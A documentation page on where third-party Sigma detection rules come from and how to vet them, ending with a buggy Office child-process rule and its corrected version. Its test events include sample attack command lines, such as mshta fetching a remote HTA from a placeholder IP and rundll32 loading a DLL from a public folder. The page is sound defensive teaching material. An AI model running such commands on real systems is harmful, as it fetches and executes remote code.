---
icon: shield
title: Other rule sources
description: Where else Sigma rules come from, and how to vet one before you use it.
badges: ["Hayabusa", "Chainsaw", "community", "vetting"]
---

SigmaHQ is the largest public collection of Sigma rules, but it is not the only one. Forensic tools ship their own curated copies, threat intelligence teams attach rules to their reports, consultancies publish rule sets from their investigations, and vendors keep detection repositories in formats of their own. Sooner or later someone on your team will paste in a rule from a blog post after a big disclosure, usually under time pressure.

These rules vary widely in quality. A SigmaHQ rule has been through schema checks, review by maintainers, and automated tests against baseline Windows logs. A rule from a blog post may never have been run against a single event.

This page describes the main sources and gives a checklist for vetting any third-party rule. It finishes with a rule that looks correct and matches nothing.

## Where rules come from

The table summarises the sources most teams meet. "Format" matters as much as quality, because a rule written for a forensic tool can be valid Sigma and still be the wrong rule to put in a SIEM.

| Source | What it is | Format and quality notes |
| --- | --- | --- |
| [SigmaHQ](https://github.com/SigmaHQ/sigma) | The main community repository, with release packages | Reviewed, tested in CI, licensed under the Detection Rule License |
| [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules) | A curated copy of SigmaHQ for the Hayabusa EVTX scanner, plus Hayabusa's own rules | Sigma with concrete `Channel` and `EventID` added, new rule IDs, extra copies for built-in Windows logs |
| [Chainsaw](https://github.com/WithSecureLabs/chainsaw) | A forensic tool that runs Sigma rules over EVTX files | Ships no Sigma rules in the repository; you point it at a SigmaHQ checkout with a field mapping file. Its own `rules/` folder uses a Chainsaw format |
| [The DFIR Report](https://github.com/The-DFIR-Report/Sigma-Rules) | Rules from published intrusion reports | Public rules are now contributed directly to SigmaHQ; a private rule set is sold separately |
| Community repositories | Individual researchers' collections, such as [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules) | Often useful ideas, often older syntax and environment-specific field names |
| Threat reports and blog posts | Rules attached to a write-up of one campaign or exploit | Usually written quickly for one sample, rarely tested against benign data |
| Vendor repositories | Splunk's [security_content](https://github.com/splunk/security_content), Elastic's [detection-rules](https://github.com/elastic/detection-rules) | Not Sigma: Splunk uses its own YAML with SPL, Elastic uses TOML with KQL, EQL or ES\|QL. Translate the logic by hand |

## Curated copies

Hayabusa's repository is a useful example of what happens when a tool adapts SigmaHQ rules for its own needs. According to its [README](https://github.com/Yamato-Security/hayabusa-rules), it keeps only rules that most Sigma tools can parse and replaces the abstract `logsource` with the concrete event log channel and event ID. It also adds converted copies of `process_creation` and `registry` rules so they work on built-in Windows logs as well as Sysmon. Here is the start of one of its converted rules:

```yaml [sigma/builtin/network_connection/net_connection_win_remote_access_tools_anydesk_incoming_connection.yml]
title: Remote Access Tool - AnyDesk Incoming Connection
id: 5a099129-36a4-b13b-5345-9f37b231fb5c
related:
  - id: d58ba5c6-0ed7-4b9d-a433-6878379efda9
    type: derived
status: experimental
logsource:
  category: network_connection
  product: windows
detection:
  network_connection:
    EventID: 5156
    Channel: Security
  selection:
    Application|endswith:
      - \AnyDesk.exe
      - \AnyDeskMSI.exe
    Direction: '%%14592'
  condition: network_connection and selection
ruletype: Sigma
```

Hayabusa follows the forking convention correctly: the converted rule has its own `id` and points back to the SigmaHQ original with `type: derived`. It is also tied to raw Windows Security events, with the `Application` field and the `%%14592` direction code from event 5156. That is the right shape for a tool that reads EVTX files, and the wrong shape for a SIEM that receives Sysmon or EDR data through a field mapping.

Use these curated copies with the tool they were made for. If you want the same detection in your SIEM, take the SigmaHQ original that `related` points to and convert it with your own [pipeline](/docs/pipelines). That keeps the upstream `id`, so your filters, your deprecation checks and the next SigmaHQ release all line up.

> [!WARNING] Filters do not follow a copy
> A [Sigma filter](/docs/pipelines/filters) names rules by `id`. If you load a Hayabusa copy next to, or instead of, the SigmaHQ original, the filters you wrote for the original do not apply to the copy, and the exclusions you tuned come back as alerts.

## Rules in threat reports

Rules published alongside a threat report have a different purpose from rules in a curated repository. They are written to find one campaign, often within days of its discovery, and their value is speed rather than polish. Many describe indicators, such as a specific file name, a mutex or a hard-coded path, which the attacker can change in their next build.

Treat them as emerging-threat rules. Run them retrospectively against the last 30 to 90 days of data first, because that is when they are most useful, and expect to retire them within months. If a report's rule describes behaviour rather than indicators, it is worth the extra work of generalising it into a rule for `rules/local/` with a reference back to the report.

> [!FIELD] The DFIR Report, 2021
> SigmaHQ's Office child process rule cites The DFIR Report's [2021 Sodinokibi (REvil) intrusion](https://thedfirreport.com/2021/03/29/sodinokibi-aka-revil-ransomware/) among its references, which is how report findings should end up: folded into a maintained rule. The DFIR Report's own [rule repository](https://github.com/The-DFIR-Report/Sigma-Rules) now says its public rules go straight to SigmaHQ, so search there for the report's name before you copy a rule out of a write-up.

## Vetting a third-party rule

Every external rule should pass the same checks before it reaches production, whatever its source. Most of the checks take a minute, and the first three catch the majority of broken rules.

1. **It parses and validates.** Run `sigma check --fail-on-issues` on it. Rules that use the old aggregation syntax (`condition: selection | count() by Computer > 20` with a `timeframe`) are rejected by pySigma, which explains that the pipe syntax has been replaced by [correlation rules](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md). Rewrite them as correlations instead of deleting the aggregation.
2. **It is valid YAML in the way you think.** YAML allows the same key twice in a mapping, and the parser silently keeps only the last one. A selection with two `CommandLine|contains:` keys loses its first list, converts without errors, and passes `sigma check`. SigmaHQ runs [yamllint](https://yamllint.readthedocs.io/) on its repository, and its default `key-duplicates` rule catches this.
3. **Its log source exists in your data.** Check `product`, `category` and `service` against what your SIEM receives. A rule for `category: pipe_created` needs Sysmon event 17 or 18, and many Sysmon configurations do not log it.
4. **Its field names follow the taxonomy.** Sigma rules for `process_creation` use Sysmon-style names (`Image`, `ParentImage`, `CommandLine`), and your pipeline maps those. A rule that uses `NewProcessName` from Windows event 4688 under `category: process_creation` bypasses that mapping and matches nothing in most SIEMs.
5. **Its values use the right modifiers.** A field without a modifier is an exact, whole-value match. `ParentImage: 'winword.exe'` never matches a full path. The example below shows this bug.
6. **Its level is honest.** Compare the `level` with what a match would mean in your environment. A rule that fires on every `whoami` is not `high`, however it is labelled.
7. **Its false positives are written down.** `Unknown` is an acceptable answer from an author, but it means the testing is yours to do.
8. **It has a licence and a reference.** Without a licence you may not be allowed to redistribute it, and without a reference you cannot check the behaviour it was written for.
9. **It matches test events.** Build at least one event the rule must match and one it must ignore, from your own data where possible, and keep them with the rule.

## A rule that matches nothing

The rule below is the kind of thing that circulates after a phishing campaign: Office applications starting a script host or a LOLBin, rated `high`. The idea is sound, and SigmaHQ has a much larger rule for the same behaviour ([Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)). This version has a bug that only shows up against real events.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage:
      - 'winword.exe'
      - 'excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "Word starts mshta", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "Excel starts rundll32", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "Word printing", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

The two benign events behave as expected, but only because the rule matches nothing at all. Both attacks show in red. The converted query looks plausible at first glance, which is exactly why this kind of bug survives review.

Before reading on, find the bug and fix it in the editor. Compare the `ParentImage` values in the rule with the values in the events, and remember what a field without a modifier means.

## The fix

`ParentImage: 'winword.exe'` asks for a parent process whose whole path is `winword.exe`. Process creation events record the full path, `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, so the comparison never succeeds. The `Image` list next to it is correct because it uses `|endswith` and a leading backslash, and the fix is to do the same for the parent. The rule does not need to deal with case either, because the Sigma specification treats values as case-insensitive, so `\winword.exe` matches `WINWORD.EXE` in the test events. Whether the converted query keeps that promise depends on the backend. The ES|QL output above compares with case, as the [Elastic page](/docs/elastic) explains, so a rule that leans on mixed-case paths needs a `TO_LOWER` there or a different Elastic language.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="9-11"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "Word starts mshta", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "Excel starts rundll32", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "Word printing", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

The leading backslash matters as much as the modifier. Without it, `|endswith: 'excel.exe'` would also match a parent called `notexcel.exe`. With both fixes in place, all four events behave as expected.

> [!FIELD] Follina, 2022
> In May 2022 the Follina exploit (CVE-2022-30190) made Word start `msdt.exe` through the `ms-msdt:` URL scheme, with no macro involved, as [Sophos X-Ops](https://www.sophos.com/en-us/blog/follina-word-doc-taps-previously-unknown-microsoft-office-vulnerability) and others showed. SigmaHQ's Office child process rule lists `msdt.exe` among its children and cites the [DoublePulsar write-up](https://doublepulsar.com/follina-a-microsoft-office-code-execution-vulnerability-1a47fce5629e). A three-entry list like the one above would have missed it.

This rule is still not ready for production. It is a narrower and older version of a rule SigmaHQ already maintains, and adopting the SigmaHQ rule instead means someone else keeps it current.

That is the last check on the list, and often the most useful one: before adopting a third-party rule, search SigmaHQ for the same behaviour. If a maintained rule exists, use it and keep the third-party rule's extra ideas as a fork with `related: type: derived`, as described on the [managing detections page](/docs/packs/managing).

## References

- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules)
- [Chainsaw](https://github.com/WithSecureLabs/chainsaw)
- [The DFIR Report: Sigma rules](https://github.com/The-DFIR-Report/Sigma-Rules)
- [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules)
- [Splunk security_content](https://github.com/splunk/security_content)
- [Elastic detection-rules](https://github.com/elastic/detection-rules)
- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [SigmaHQ yamllint configuration](https://github.com/SigmaHQ/sigma/blob/master/.yamllint)
- [yamllint: key-duplicates](https://yamllint.readthedocs.io/en/stable/rules.html#module-yamllint.rules.key_duplicates)
- [The DFIR Report: Sodinokibi (aka REvil) ransomware (2021)](https://thedfirreport.com/2021/03/29/sodinokibi-aka-revil-ransomware/)
- [Sophos: Follina Word doc taps previously unknown Microsoft Office vulnerability (2022)](https://www.sophos.com/en-us/blog/follina-word-doc-taps-previously-unknown-microsoft-office-vulnerability)
- [DoublePulsar: Follina, a Microsoft Office code execution vulnerability](https://doublepulsar.com/follina-a-microsoft-office-code-execution-vulnerability-1a47fce5629e)
- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
